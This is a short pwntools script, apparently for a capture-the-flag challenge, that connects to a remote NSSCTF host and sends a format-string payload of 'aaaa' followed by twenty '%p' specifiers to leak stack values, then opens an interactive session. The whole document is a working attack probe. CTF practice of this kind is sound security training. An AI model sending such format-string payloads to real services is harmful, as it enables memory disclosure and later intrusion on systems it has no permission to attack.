from pwn import *

context(arch = 'i386', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn','27431')

payload = b'a' * 4 + b'%p ' * 20

p.send(payload)
p.interactive()